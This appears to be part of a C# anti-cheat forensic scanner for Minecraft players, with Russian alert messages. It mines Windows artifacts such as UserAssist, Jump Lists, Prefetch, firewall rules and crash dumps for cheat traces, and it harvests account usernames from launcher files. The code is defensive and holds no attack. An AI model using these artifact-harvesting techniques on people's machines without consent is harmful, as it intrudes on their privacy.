            string prismAcc = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData), "PrismLauncher\\accounts.json");
            TryExtractAltsFromJson(prismAcc, "PrismLauncher", "\"name\"\\s*:\\s*\"([A-Za-z0-9_]{3,16})\"", seen, alts);
        }

        private static void TryExtractAltsFromJson(string path, string src, string regex, HashSet<string> seen, List<AltAccount> alts)
        {
            try
            {
                if (!File.Exists(path)) return;
                string txt = File.ReadAllText(path, Encoding.UTF8);
                string ts = File.GetLastWriteTime(path).ToString("yyyy-MM-dd HH:mm");
                foreach (Match m in Regex.Matches(txt, regex))
                {
                    string u = m.Groups[1].Value;
                    string low = u.ToLowerInvariant();
                    if (low == "default" || low == "latest" || low == "fabric" || low == "forge" || low == "optifine" || low == "release" || low == "snapshot") continue;
                    if (seen.Add(u) && alts.Count < 40)
                    {
                        AltAccount a = new AltAccount();
                        a.Username = u; a.Source = src; a.LastSeen = ts;
                        alts.Add(a);
                    }
                }
            }
            catch { }
        }

        private static string Rot13(string s)
        {
            char[] arr = s.ToCharArray();
            for (int i = 0; i < arr.Length; i++)
            {
                char c = arr[i];
                if (c >= 'a' && c <= 'z') arr[i] = (char)('a' + (c - 'a' + 13) % 26);
                else if (c >= 'A' && c <= 'Z') arr[i] = (char)('A' + (c - 'A' + 13) % 26);
            }
            return new string(arr);
        }

        private static void ScanUserAssist(List<DateTime> mcStarts, List<ForensicAlert> alerts, List<TimelineEvent> timeline)
        {
            string[] guids = new string[]
            {
                "Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\UserAssist\\{CEBFF5CD-ACE2-4F4F-9178-9926F41749EA}\\Count",
                "Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\UserAssist\\{F4E57C4B-2036-45F0-A9AB-443BCFE33D9F}\\Count"
            };
            foreach (string sub in guids)
            {
                try
                {
                    using (RegistryKey key = Registry.CurrentUser.OpenSubKey(sub))
                    {
                        if (key == null) continue;
                        foreach (string valName in key.GetValueNames())
                        {
                            string decoded = Rot13(valName);
                            string decLow = decoded.ToLowerInvariant();
                            DateTime runDt = DateTime.MinValue;
                            int runCount = 0;
                            try
                            {
                                byte[] data = key.GetValue(valName) as byte[];
                                if (data != null && data.Length >= 68)
                                {
                                    runCount = BitConverter.ToInt32(data, 4);
                                    long ft = BitConverter.ToInt64(data, 60);
                                    if (ft > 0) runDt = DateTime.FromFileTime(ft);
                                }
                            }
                            catch { }
                            string tsStr = runDt > DateTime.MinValue ? runDt.ToString("yyyy-MM-dd HH:mm:ss") : "";

                            SigDef sig = MatchDiskSignature(decoded);
                            if (sig != null)
                            {
                                ForensicAlert a = new ForensicAlert();
                                a.Source = "userassist";
                                a.Severity = sig.Severity;
                                a.Title = "[UserAssist] Запускался: " + sig.Label;
                                a.Detail = string.Format("След запуска в реестре Windows (запусков: {0}). Даже если файл удалён!", runCount);
                                a.Path = decoded;
                                a.Timestamp = tsStr;
                                alerts.Add(a);
                                if (runDt > DateTime.MinValue)
                                    AddTimeline(timeline, runDt, "UserAssist", "Запуск (ЧИТ: " + sig.Label + ")", decoded, "high");
                            }
                            else if ((decLow.Contains("idle (python") || decLow.Contains("idle.pyw") || decLow.EndsWith("pythonw.exe")) &&
                                     runDt > DateTime.MinValue && (DateTime.Now - runDt).TotalHours <= 48)
                            {
                                bool near = IsNearAnyMcStart(runDt, mcStarts, 60) || (DateTime.Now - runDt).TotalHours <= 3;
                                alerts.Add(MakeAlert("userassist", near ? "high" : "medium",
                                    "[UserAssist] Запускался Python IDLE Shell!",
                                    string.Format("Ярлык IDLE / pythonw.exe запускался {0} (всего запусков: {1}) — используется для скрытого Python-инжекта.", tsStr, runCount),
                                    decoded, runDt));
                                AddTimeline(timeline, runDt, "UserAssist", "Запуск Python IDLE", decoded, near ? "high" : "medium");
                            }
                        }
                    }
                }
                catch { }
            }
        }

        private static void ScanMuiCache(List<ForensicAlert> alerts)
        {
            try
            {
                using (RegistryKey key = Registry.CurrentUser.OpenSubKey("Software\\Classes\\Local Settings\\Software\\Microsoft\\Windows\\Shell\\MuiCache"))
                {
                    if (key == null) return;
                    HashSet<string> seen = new HashSet<string>(StringComparer.OrdinalIgnoreCase);
                    foreach (string valName in key.GetValueNames())
                    {
                        string val = (key.GetValue(valName) ?? "").ToString();
                        string comb = valName + " " + val;
                        SigDef sig = MatchDiskSignature(comb);
                        if (sig != null && seen.Add(valName))
                        {
                            ForensicAlert a = new ForensicAlert();
                            a.Source = "muicache";
                            a.Severity = sig.Severity;
                            a.Title = "[MuiCache] След программы: " + sig.Label;
                            a.Detail = "Найдено в кэше запускаемых программ Windows (" + val + ").";
                            a.Path = valName;
                            a.Timestamp = "";
                            alerts.Add(a);
                        }
                    }
                }
            }
            catch { }
        }

        // ExecutedProgramList heuristic (Manual Alpha §8): EXE in user folder with EMPTY ProductName & CompanyName run near Minecraft!
        private static void CheckEmptyVersionInfoExe(string exePath, DateTime ts, string tag, List<DateTime> mcStarts, List<ForensicAlert> alerts, List<TimelineEvent> timeline)
        {
            try
            {
                if (string.IsNullOrEmpty(exePath) || !File.Exists(exePath)) return;
                string low = exePath.ToLowerInvariant();
                if (!low.EndsWith(".exe") || IsBenignTempInstaller(low)) return;
                bool inUserDrop = low.Contains("\\downloads\\") || low.Contains("\\desktop\\") || low.Contains("\\temp\\") ||
                                  low.Contains("\\users\\public\\") || low.Contains("\\documents\\");
                if (!inUserDrop) return;
                bool nearMc = IsNearAnyMcStart(ts, mcStarts, 60);
                bool veryRecent = ts > DateTime.MinValue && (DateTime.Now - ts).TotalHours <= 6;
                if (!nearMc && !veryRecent) return;

                FileVersionInfo fvi = FileVersionInfo.GetVersionInfo(exePath);
                if (string.IsNullOrWhiteSpace(fvi.ProductName) && string.IsNullOrWhiteSpace(fvi.CompanyName))
                {
                    string fn = Path.GetFileName(exePath);
                    alerts.Add(MakeAlert("nometa", nearMc ? "high" : "medium",
                        tag + " EXE без ProductName/CompanyName: " + fn,
                        nearMc ? "Запускался рядом со стартом Minecraft и не имеет метаданных издателя/продукта (характерно для кастомных лоадеров и кликеров)." : "Исполняемый файл в пользовательской папке без ProductName и CompanyName (проверьте вручную).",
                        exePath, ts));
                    AddTimeline(timeline, ts, "NoMeta", "Запуск EXE без метаданных", fn, nearMc ? "high" : "medium");
                }
            }
            catch { }
        }

        private static string ExtractFirstPathFromBinary(byte[] data)
        {
            if (data == null || data.Length < 16) return "";
            Regex pathRx = new Regex("[A-Za-z]:\\\\[^\\x00-\\x1F\"<>|*?\r\n]{4,220}\\.(jar|dll|exe|zip|rar|py|pyw|ahk|amc)", RegexOptions.IgnoreCase);
            string utf16 = Encoding.Unicode.GetString(data);
            Match m = pathRx.Match(utf16);
            if (m.Success) return m.Value.Trim();
            string ascii = Encoding.GetEncoding("ISO-8859-1").GetString(data);
            m = pathRx.Match(ascii);
            return m.Success ? m.Value.Trim() : "";
        }

        private static void ScanRecentLnk(List<ForensicAlert> alerts, List<TimelineEvent> timeline)
        {
            string recentDir = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData), "Microsoft\\Windows\\Recent");
            if (!Directory.Exists(recentDir)) return;
            HashSet<string> seen = new HashSet<string>(StringComparer.OrdinalIgnoreCase);
            try
            {
                foreach (string lnk in Directory.GetFiles(recentDir, "*.lnk"))
                {
                    string fn = Path.GetFileName(lnk);
                    DateTime ts = File.GetLastWriteTime(lnk);
                    string targetPath = "";
                    try
                    {
                        FileInfo fi = new FileInfo(lnk);
                        if (fi.Length > 32 && fi.Length < 256 * 1024)
                            targetPath = ExtractFirstPathFromBinary(File.ReadAllBytes(lnk));
                    }
                    catch { }

                    string checkStr = string.IsNullOrEmpty(targetPath) ? fn : (fn + " " + targetPath);
                    SigDef sig = MatchDiskSignature(checkStr);
                    if (sig != null && seen.Add("sig|" + (string.IsNullOrEmpty(targetPath) ? fn : targetPath)))
                    {
                        alerts.Add(MakeAlert("recent", sig.Severity, "[Recent] Недавно открывался: " + sig.Label,
                            "Ярлык в папке Недавние (Recent) — файл открывался или распаковывался.", string.IsNullOrEmpty(targetPath) ? lnk : targetPath, ts));
                        AddTimeline(timeline, ts, "Recent", "Открыт файл (ЧИТ: " + sig.Label + ")", fn, "high");
                        continue;
                    }

                    if ((DateTime.Now - ts).TotalHours <= 24 && !string.IsNullOrEmpty(targetPath))
                    {
                        string tLow = targetPath.ToLowerInvariant();
                        bool isExecOrMod = tLow.EndsWith(".jar") || tLow.EndsWith(".dll") || tLow.EndsWith(".exe") || tLow.EndsWith(".py") || tLow.EndsWith(".pyw");
                        if (isExecOrMod && targetPath.Length >= 3 && targetPath[1] == ':' && IsDriveMounted(targetPath) && !File.Exists(targetPath) && !IsBenignTempInstaller(tLow) && seen.Add("del|" + targetPath))
                        {
                            alerts.Add(MakeAlert("recent", "medium", "[Recent] Недавно открытый файл был удалён: " + Path.GetFileName(targetPath),
                                "Ярлык в Recent указывает на .jar/.dll/.exe/.py, которого уже нет на диске (возможна «Помеха»).", targetPath, ts));
                            AddTimeline(timeline, ts, "Recent", "Открыт и УДАЛЁН", Path.GetFileName(targetPath), "medium");
                        }
                        else if (tLow.EndsWith(".jar") || tLow.EndsWith(".zip") || tLow.EndsWith(".rar") || tLow.Contains("\\mods\\"))
                        {
                            AddTimeline(timeline, ts, "Recent", "Открыт файл/архив", Path.GetFileName(targetPath), "info");
                        }
                    }
                }
            }
            catch { }
        }

        // JumpListExplorer Engine (Manual Alpha §7): parses AutomaticDestinations & CustomDestinations directly in memory (zero Admin, survives deletion!)
        private static void ScanJumpLists(List<ForensicAlert> alerts, List<TimelineEvent> timeline)
        {
            string recentRoot = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData), "Microsoft\\Windows\\Recent");
            string[] dirs = new string[]
            {
                Path.Combine(recentRoot, "AutomaticDestinations"),
                Path.Combine(recentRoot, "CustomDestinations")
            };
            Regex pathRx = new Regex("[A-Za-z]:\\\\(?:[^\\x00-\\x1F\"<>|*?\r\n\\\\]{1,64}\\\\){1,8}[^\\x00-\\x1F\"<>|*?\r\n\\\\]{1,96}\\.(?:jar|dll|exe|zip|rar|py|pyw|ahk|amc)", RegexOptions.IgnoreCase | RegexOptions.Compiled);
            HashSet<string> seen = new HashSet<string>(StringComparer.OrdinalIgnoreCase);
            int filesScanned = 0;
            int delCount = 0;
            string[] benignModNames = new string[]
            {
                "fabric-api", "fabric-language-kotlin", "modmenu", "sodium", "lithium", "iris",
                "ferritecore", "mousetweaks", "placeholder-api", "voicechat", "viafabricplus",
                "entityculling", "moreculling", "immediatelyfast", "cloth-config", "architectury",
                "indium", "reeses-sodium-options", "appleskin", "lambdynamiclights", "bstats",
                "modernfix", "c2me", "starlight", "krypton", "vulkanmod", "yet_another_config_lib",
                "accurateblockplacement"
            };

            foreach (string d in dirs)
            {
                if (!Directory.Exists(d)) continue;
                try
                {
                    foreach (string jl in Directory.GetFiles(d))
                    {
                        if (filesScanned++ > 90) break;
                        try
                        {
                            FileInfo fi = new FileInfo(jl);
                            if (fi.Length < 64 || fi.Length > 4 * 1024 * 1024) continue;
                            byte[] data;
                            using (FileStream fs = new FileStream(jl, FileMode.Open, FileAccess.Read, FileShare.ReadWrite | FileShare.Delete))
                            {
                                data = new byte[fi.Length];
                                int pos = 0;
                                while (pos < data.Length) { int r = fs.Read(data, pos, data.Length - pos); if (r <= 0) break; pos += r; }
                            }
                            bool recentJl = (DateTime.Now - fi.LastWriteTime).TotalHours <= 48;
                            string[] chunks = new string[] { Encoding.Unicode.GetString(data), Encoding.GetEncoding("ISO-8859-1").GetString(data) };
                            for (int c = 0; c < chunks.Length; c++)
                            {
                                foreach (Match m in pathRx.Matches(chunks[c]))
                                {
                                    string pFound = m.Value.Trim();
                                    string pLow = pFound.ToLowerInvariant();
                                    if (pLow.Contains("enjoy.bat") || pLow.Contains("mc_checker") || !seen.Add(pLow)) continue;
                                    SigDef sig = MatchDiskSignature(pFound);
                                    if (sig != null)
                                    {
                                        alerts.Add(MakeAlert("jumplist", sig.Severity, "[JumpList] Открывался файл: " + sig.Label,
                                            "След сохранился в Windows Jump Lists (AutomaticDestinations/CustomDestinations) даже после удаления файла.", pFound, fi.LastWriteTime));
                                        AddTimeline(timeline, fi.LastWriteTime, "JumpList", "Открыт (ЧИТ: " + sig.Label + ")", Path.GetFileName(pFound), "high");
                                    }
                                    else if (recentJl && delCount < 12 && (pLow.EndsWith(".jar") || pLow.EndsWith(".dll") || pLow.EndsWith(".exe")) &&
                                             (pLow.Contains("\\downloads\\") || pLow.Contains("\\desktop\\") || pLow.Contains("\\temp\\") || pLow.Contains("\\mods\\")) &&
                                             !IsBenignTempInstaller(pLow) && IsDriveMounted(pFound) && !File.Exists(pFound))
                                    {
                                        string fnLow = Path.GetFileName(pLow);
                                        bool isBenignMod = false;
                                        for (int bi = 0; bi < benignModNames.Length; bi++)
                                            if (fnLow.StartsWith(benignModNames[bi])) { isBenignMod = true; break; }
                                        if (isBenignMod) continue;
                                        delCount++;
                                        alerts.Add(MakeAlert("jumplist", "medium", "[JumpList] Удалённый файл после открытия: " + Path.GetFileName(pFound),
                                            "Файл числится в свежем JumpList (≤48ч), но уже удалён с диска — проверьте в USN Journal.", pFound, fi.LastWriteTime));
                                        AddTimeline(timeline, fi.LastWriteTime, "JumpList", "Открыт и УДАЛЁН", Path.GetFileName(pFound), "medium");
                                    }
                                }
                            }
                        }
                        catch { }
                    }
                }
                catch { }
            }
        }

        // Cleaner-Surviving Registry & Crash Forensics: Firewall Rules, Audio Mixer History, GPU Prefs, CrashDumps / WER!
        private static void ScanDeepRegistryAndCrashDumps(List<ForensicAlert> alerts, List<TimelineEvent> timeline)
        {
            HashSet<string> seen = new HashSet<string>(StringComparer.OrdinalIgnoreCase);

            // 1. Windows Firewall Rules (records FULL path of any .exe that opened a network socket — survives BAM/Prefetch/PCA/USN wipes!)
            try
            {
                using (RegistryKey key = Registry.LocalMachine.OpenSubKey("SYSTEM\\CurrentControlSet\\Services\\SharedAccess\\Parameters\\FirewallPolicy\\FirewallRules"))
                {
                    if (key != null)
                    {
                        foreach (string vn in key.GetValueNames())
                        {
                            string val = (key.GetValue(vn) ?? "").ToString();
                            int appIdx = val.IndexOf("App=", StringComparison.OrdinalIgnoreCase);
                            if (appIdx < 0) continue;
                            int endIdx = val.IndexOf('|', appIdx + 4);
                            string appPath = (endIdx > 0 ? val.Substring(appIdx + 4, endIdx - appIdx - 4) : val.Substring(appIdx + 4)).Trim();
                            if (appPath.Length < 5 || !seen.Add("fw|" + appPath)) continue;
                            SigDef sig = MatchDiskSignature(appPath);
                            if (sig != null)
                                alerts.Add(MakeAlert("firewall", sig.Severity, "[Firewall] Программа выходила в сеть: " + sig.Label,
                                    "Запись в правилах брандмауэра Windows (сохраняется даже после удаления файла и очистки Prefetch/BAM).", appPath, DateTime.MinValue));
                        }
                    }
                }
            }
            catch { }

            // 2. Audio Mixer PolicyStore (records paths of EXEs that played audio — survives almost every cleaner!)
            try
            {
                using (RegistryKey key = Registry.CurrentUser.OpenSubKey("Software\\Microsoft\\Internet Explorer\\LowRegistry\\Audio\\PolicyConfig\\PropertyStore"))
                {
                    if (key != null)
                    {
                        foreach (string sub in key.GetSubKeyNames())
                        {
                            try
                            {
                                using (RegistryKey sk = key.OpenSubKey(sub))
                                {
                                    string v = sk != null ? (sk.GetValue("") ?? "").ToString() : "";
                                    if (string.IsNullOrEmpty(v)) continue;
                                    SigDef sig = MatchDiskSignature(v);
                                    if (sig != null && seen.Add("audio|" + sig.Pattern))
                                        alerts.Add(MakeAlert("audio", sig.Severity, "[AudioMixer] След программы: " + sig.Label,
                                            "Сохраняется в реестре микшера громкости Windows даже после очистки следов.", Truncate(v, 180), DateTime.MinValue));
                                }
                            }
                            catch { }
                        }
                    }
                }
            }
            catch { }

            // 3. DirectX UserGpuPreferences (GPU app list)
            try
            {
                using (RegistryKey key = Registry.CurrentUser.OpenSubKey("Software\\Microsoft\\DirectX\\UserGpuPreferences"))
                {
                    if (key != null)
                    {
                        foreach (string vn in key.GetValueNames())
                        {
                            SigDef sig = MatchDiskSignature(vn);
                            if (sig != null && seen.Add("gpu|" + vn))
                                alerts.Add(MakeAlert("gpu", sig.Severity, "[GPU Prefs] След программы: " + sig.Label,
                                    "Найдено в списке GPU-приложений DirectX.", vn, DateTime.MinValue));
                        }
                    }
                }
            }
            catch { }

            // 4. CrashDumps & WER ReportArchive
            string[] crashDirs = new string[]
            {
                Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData), "CrashDumps"),
                Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.CommonApplicationData), "Microsoft\\Windows\\WER\\ReportArchive")
            };
            foreach (string cd in crashDirs)
            {
                if (!Directory.Exists(cd)) continue;
                try
                {
                    foreach (string entry in Directory.GetFileSystemEntries(cd))
                    {
                        string name = Path.GetFileName(entry);
                        SigDef sig = MatchDiskSignature(name);
                        if (sig != null && seen.Add("crash|" + name))
                            alerts.Add(MakeAlert("crash", sig.Severity, "[CrashDump/WER] След падения чита: " + sig.Label,
                                "Обнаружен дамп/отчёт об ошибке программы в Windows Error Reporting.", entry, Directory.GetLastWriteTime(entry)));
                    }
                }
                catch { }
            }
        }

        // Manual BETA Checks (§4-8): options.txt resourcepack spoof, versions/*.jar > 50MB, baritone <14d server caches, global DoomsDay net/java/i.cl scan!
        private static void ScanManualBetaArtifacts(List<string> gameDirs, List<ForensicAlert> alerts, List<ForensicAlert> rpAlerts, List<ForensicAlert> antiSsAlerts, List<TimelineEvent> timeline)
        {
            HashSet<string> seen = new HashSet<string>(StringComparer.OrdinalIgnoreCase);

            foreach (string gd in gameDirs)
            {
                if (string.IsNullOrEmpty(gd) || !Directory.Exists(gd)) continue;

                // 1. versions/<ver>/<ver>.jar > 50 MB (Manual BETA §5)
                string verRoot = Path.Combine(gd, "versions");
                if (Directory.Exists(verRoot))
                {
                    try
                    {
                        foreach (string vDir in Directory.GetDirectories(verRoot))
                        {
                            foreach (string jar in Directory.GetFiles(vDir, "*.jar"))
                            {
                                FileInfo fi = new FileInfo(jar);
                                if (fi.Length > 50L * 1024L * 1024L && seen.Add("bigver|" + jar))
                                {
                                    double mb = fi.Length / (1024.0 * 1024.0);
                                    alerts.Add(MakeAlert("versions", "high",
                                        string.Format("[versions.jar > 50 МБ] {0} ({1:F1} МБ)!", fi.Name, mb),
                                        "Ванильный client.jar весит ~20–32 МБ. Вес > 50 МБ — характерный признак встроенного чит-клиента (Manual BETA).",
                                        jar, fi.LastWriteTime));
                                    AddTimeline(timeline, fi.LastWriteTime, "Versions", string.Format("Большой .jar ({0:F0} МБ)", mb), fi.Name, "high");
                                }
                            }
                        }
                    }
                    catch { }
                }

                // 2. options.txt active resourcePacks vs resourcepacks/ folder check (Manual BETA §4)
                string optPath = Path.Combine(gd, "options.txt");
                string rpDir = Path.Combine(gd, "resourcepacks");
                if (File.Exists(optPath))
                {
                    try
                    {
                        foreach (string ln in File.ReadAllLines(optPath, Encoding.UTF8))
                        {
                            if (!ln.StartsWith("resourcePacks:", StringComparison.OrdinalIgnoreCase)) continue;
                            foreach (Match m in Regex.Matches(ln, "\"file/([^\"]+)\""))
                            {
                                string packName = m.Groups[1].Value.Trim();
                                if (string.IsNullOrEmpty(packName)) continue;
                                SigDef sig = MatchDiskSignature(packName);
                                if (sig != null && seen.Add("optrp|" + packName))
                                {
                                    rpAlerts.Add(MakeAlert("resourcepack", "high", "[options.txt] Активный чит-ресурспак: " + packName,
                                        "Ресурспак прописан как включённый в options.txt.", optPath, File.GetLastWriteTime(optPath)));
                                }
                                string expectedPath = Path.Combine(rpDir, packName);
                                if (Directory.Exists(rpDir) && !File.Exists(expectedPath) && !Directory.Exists(expectedPath) && seen.Add("spoof|" + expectedPath))
                                {
                                    antiSsAlerts.Add(MakeAlert("antiss", "medium", "[options.txt] Активный ресурспак отсутствует в папке: " + packName,
                                        "Пак указан включённым в options.txt, но его нет в папке resourcepacks (удалён или подмена папки).", optPath, File.GetLastWriteTime(optPath)));
                                }
                            }
                            break;
                        }
                    }
                    catch { }
                }

                // 3. <gameDir>\baritone server domain caches modified < 14 days (Manual BETA §6)
                ScanBaritoneDir(Path.Combine(gd, "baritone"), seen, alerts, timeline);
            }
            // 4. C:\baritone (Manual BETA §7)
            ScanBaritoneDir("C:\\baritone", seen, alerts, timeline);

            // 5. Global DoomsDay JAR signature scan (ext:jar size:30kb..10mb utf8content:net/java/i.cl — Manual BETA §8)
            byte[] ddNeedle = Encoding.ASCII.GetBytes("net/java/i.cl");
            List<string> jarRoots = new List<string>();
            string user = Environment.GetFolderPath(Environment.SpecialFolder.UserProfile);
            jarRoots.Add(Path.Combine(user, "Downloads"));
            jarRoots.Add(Environment.GetFolderPath(Environment.SpecialFolder.DesktopDirectory));
            jarRoots.Add(Environment.GetFolderPath(Environment.SpecialFolder.MyDocuments));
            jarRoots.Add(Path.GetTempPath());
            foreach (string gd in gameDirs) jarRoots.Add(gd);

            int jarsChecked = 0;
            foreach (string root in jarRoots)
            {
                if (string.IsNullOrEmpty(root) || !Directory.Exists(root) || jarsChecked >= 350) continue;
                ScanFolderForDoomsdayJar(root, 0, root.Equals(Path.GetTempPath(), StringComparison.OrdinalIgnoreCase) ? 0 : 2, ddNeedle, seen, alerts, timeline, ref jarsChecked);
            }
        }

        private static void ScanBaritoneDir(string bDir, HashSet<string> seen, List<ForensicAlert> alerts, List<TimelineEvent> timeline)
        {
            if (string.IsNullOrEmpty(bDir) || !Directory.Exists(bDir)) return;
            try
            {
                string fullB = Path.GetFullPath(bDir);
                if (!seen.Add("baritone_root|" + fullB)) return;
                List<string> searchRoots = new List<string>();
                searchRoots.Add(fullB);
                string cacheSub = Path.Combine(fullB, "cache");
                if (Directory.Exists(cacheSub)) searchRoots.Add(cacheSub);

                foreach (string sr in searchRoots)
                {
                    foreach (string sub in Directory.GetDirectories(sr))
                    {
                        string dn = Path.GetFileName(sub);
                        if (dn.Equals("cache", StringComparison.OrdinalIgnoreCase) || dn.Equals("schematics", StringComparison.OrdinalIgnoreCase)) continue;
                        DateTime lwt = Directory.GetLastWriteTime(sub);
                        try
                        {
                            foreach (string f in Directory.GetFiles(sub, "*", SearchOption.AllDirectories))
                            {
                                DateTime ft = File.GetLastWriteTime(f);
                                if (ft > lwt) lwt = ft;
                            }
                        }
                        catch { }
                        double ageDays = (DateTime.Now - lwt).TotalDays;
                        if (ageDays <= 14.0 && seen.Add("baritone_srv|" + sub))
                        {
                            string dnLow = dn.ToLowerInvariant();
                            bool isTargetDom = dnLow.Contains("funmoon") || dnLow.Contains("funtrainer") || dnLow.Contains("funtime") || dnLow.Contains("reallyworld") || dnLow.Contains("holyworld") || dnLow.Contains("spookytime");
                            alerts.Add(MakeAlert("baritone", "high",
                                string.Format("[Baritone < 14д] Кэш сервера: {0} ({1:F1}д назад)", dn, ageDays),
                                isTargetDom ? "Активный кэш Baritone для игрового сервера (изменялся менее 14 дней назад — Manual BETA)." : "В папке Baritone обнаружен свежий кэш мира/сервера (< 14 дней).",
                                sub, lwt));
                            AddTimeline(timeline, lwt, "Baritone", "Использование на " + dn, sub, "high");
                        }
                    }
                }
            }
            catch { }
        }

        private static void ScanFolderForDoomsdayJar(string dir, int depth, int maxDepth, byte[] needle, HashSet<string> seen, List<ForensicAlert> alerts, List<TimelineEvent> timeline, ref int checkedCount)
        {
            if (checkedCount >= 350) return;
            try
            {
                foreach (string jar in Directory.GetFiles(dir, "*.jar"))
                {
                    if (checkedCount >= 350) return;
                    if (!seen.Add("ddjar|" + jar)) continue;
                    try
                    {
                        FileInfo fi = new FileInfo(jar);
                        if (fi.Length < 30 * 1024 || fi.Length > 10 * 1024 * 1024) continue;
                        checkedCount++;
                        byte[] buf = File.ReadAllBytes(jar);
                        if (ContainsBytes(buf, needle))
                        {
                            alerts.Add(MakeAlert("doomsday", "high", "[DoomsDay] Обнаружена сигнатура net/java/i.cl в JAR: " + fi.Name,
                                string.Format("Точное совпадение с детектом DoomsDay Client (Manual BETA: ext:jar size:30kb..10mb utf8content:net/java/i.cl, размер {0} КБ).", fi.Length / 1024),
                                jar, fi.LastWriteTime));
                            AddTimeline(timeline, fi.LastWriteTime, "DoomsDay", "Обнаружен JAR (net/java/i.cl)", fi.Name, "high");
                        }
                    }
                    catch { }
                }
                if (depth < maxDepth)
                {
                    foreach (string sub in Directory.GetDirectories(dir))
                    {
                        string dn = Path.GetFileName(sub);
                        if (dn.Equals("node_modules", StringComparison.OrdinalIgnoreCase) || dn.Equals(".git", StringComparison.OrdinalIgnoreCase) ||
                            dn.Equals(".gradle", StringComparison.OrdinalIgnoreCase) || dn.Equals("libraries", StringComparison.OrdinalIgnoreCase) ||
                            dn.Equals("assets", StringComparison.OrdinalIgnoreCase) || dn.Equals("runtime", StringComparison.OrdinalIgnoreCase)) continue;
                        ScanFolderForDoomsdayJar(sub, depth + 1, maxDepth, needle, seen, alerts, timeline, ref checkedCount);
                    }
                }
            }
            catch { }
        }

        private static bool ContainsBytes(byte[] haystack, byte[] needle)
        {
            if (haystack == null || needle == null || needle.Length == 0 || haystack.Length < needle.Length) return false;
            byte first = needle[0];
            int limit = haystack.Length - needle.Length;
            int idx = 0;
            while (idx <= limit)
            {
                int pos = Array.IndexOf(haystack, first, idx, limit - idx + 1);
                if (pos < 0) return false;
                int j = 1;
                while (j < needle.Length && haystack[pos + j] == needle[j]) j++;
                if (j == needle.Length) return true;
                idx = pos + 1;
            }
            return false;
        }

        // Decompresses Windows 10/11 MAM Prefetch (.pf) via ntdll RtlDecompressBufferEx & parses SCCA v26/v30/v31 run timestamps + loaded file refs!
        private static bool ParsePrefetchBinary(string pfPath, out List<DateTime> runTimes, out int runCount, out List<string> refFiles)
        {
            runTimes = new List<DateTime>();
            runCount = 0;
            refFiles = new List<string>();
            try
            {
                byte[] raw = File.ReadAllBytes(pfPath);
                if (raw.Length < 16) return false;
                byte[] scca = null;

                if (raw[0] == 0x4D && raw[1] == 0x41 && raw[2] == 0x4D) // "MAM" compressed Win10/11
                {
                    uint uncompSize = BitConverter.ToUInt32(raw, 4);
                    if (uncompSize < 256 || uncompSize > 16 * 1024 * 1024) return false;
                    byte[] comp = new byte[raw.Length - 8];
                    Buffer.BlockCopy(raw, 8, comp, 0, comp.Length);
                    byte[] dest = new byte[uncompSize];
                    uint wsBuf, wsFrag;
                    if (RtlGetCompressionWorkSpaceSize(0x0004, out wsBuf, out wsFrag) != 0) return false;
                    IntPtr ws = Marshal.AllocHGlobal((int)Math.Max(wsBuf, 4096U));
                    try
                    {
                        uint finalSize;
                        uint st = RtlDecompressBufferEx(0x0004, dest, uncompSize, comp, (uint)comp.Length, out finalSize, ws);
                        if (st != 0) return false;
                        scca = dest;
                    }
                    finally { Marshal.FreeHGlobal(ws); }
                }
                else if (raw.Length >= 256 && raw[4] == 0x53 && raw[5] == 0x43 && raw[6] == 0x43 && raw[7] == 0x41) // "SCCA"
                {
                    scca = raw;
                }
                if (scca == null || scca.Length < 0xE0) return false;

                uint ver = BitConverter.ToUInt32(scca, 0);
                // SCCA v26 (Win8), v30 (Win10), v31 (Win11): 8x FILETIME at offset 0x80
                if (ver == 26 || ver == 30 || ver == 31)
                {
                    for (int i = 0; i < 8; i++)
                    {
                        long ft = BitConverter.ToInt64(scca, 0x80 + i * 8);
                        if (ft > 0)
                        {
                            try
                            {
                                DateTime dt = DateTime.FromFileTime(ft);
                                if (dt.Year >= 2015 && dt.Year <= DateTime.Now.Year + 1) runTimes.Add(dt);
                            }
                            catch { }
                        }
                    }
                    int rcOff = (ver == 26) ? 0xD4 : 0xD0;
                    if (rcOff + 4 <= scca.Length)
                    {
                        int rc = BitConverter.ToInt32(scca, rcOff);
                        if (rc >= 1 && rc < 1000000) runCount = rc;
                    }
                    uint strOff = BitConverter.ToUInt32(scca, 0x64);
                    uint strSize = BitConverter.ToUInt32(scca, 0x68);
                    if (strOff > 0 && strSize > 4 && (ulong)strOff + (ulong)strSize <= (ulong)scca.Length && strSize <= 2 * 1024 * 1024)
                    {
                        string all = Encoding.Unicode.GetString(scca, (int)strOff, (int)strSize);
                        string[] parts = all.Split(new char[] { '\0' }, StringSplitOptions.RemoveEmptyEntries);
                        for (int i = 0; i < parts.Length && refFiles.Count < 800; i++) refFiles.Add(parts[i]);
                    }
                }
                return runTimes.Count > 0 || refFiles.Count > 0;
            }
            catch { return false; }
        }

        private static void ScanPrefetch(bool isAdmin, List<DateTime> mcStarts, List<ForensicAlert> alerts, List<ForensicAlert> antiSsAlerts, List<TimelineEvent> timeline)
        {
            string pfDir = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.Windows), "Prefetch");
            try
            {
                if (!Directory.Exists(pfDir)) return;
                string[] files = Directory.GetFiles(pfDir, "*.pf");
                if (files.Length == 0)
                {
                    antiSsAlerts.Add(MakeAlert("prefetch", "high", "Папка Prefetch пуста!",
                        "C:\\Windows\\Prefetch не содержит .pf файлов — возможно была намеренно очищена перед проверкой!", pfDir, DateTime.Now));
                    return;
                }
                if (files.Length < 15)
                {
                    antiSsAlerts.Add(MakeAlert("prefetch", "high", string.Format("[Prefetch] Аномально мало .pf файлов ({0} шт.)!", files.Length),
                        "Обычно в Windows Prefetch 100–400 записей. Столь малое число указывает на ручную очистку или кнопку «Очистка».", pfDir, DateTime.Now));
                }

                List<DateTime> javawLaunchTimes = new List<DateTime>();
                List<DateTime> consentTimes = new List<DateTime>();
                List<DateTime> pywTimes = new List<DateTime>();
                List<DateTime> curlTimes = new List<DateTime>();
                List<KeyValuePair<string, DateTime>> ahkTimes = new List<KeyValuePair<string, DateTime>>();
                bool hasJavawPf = false;
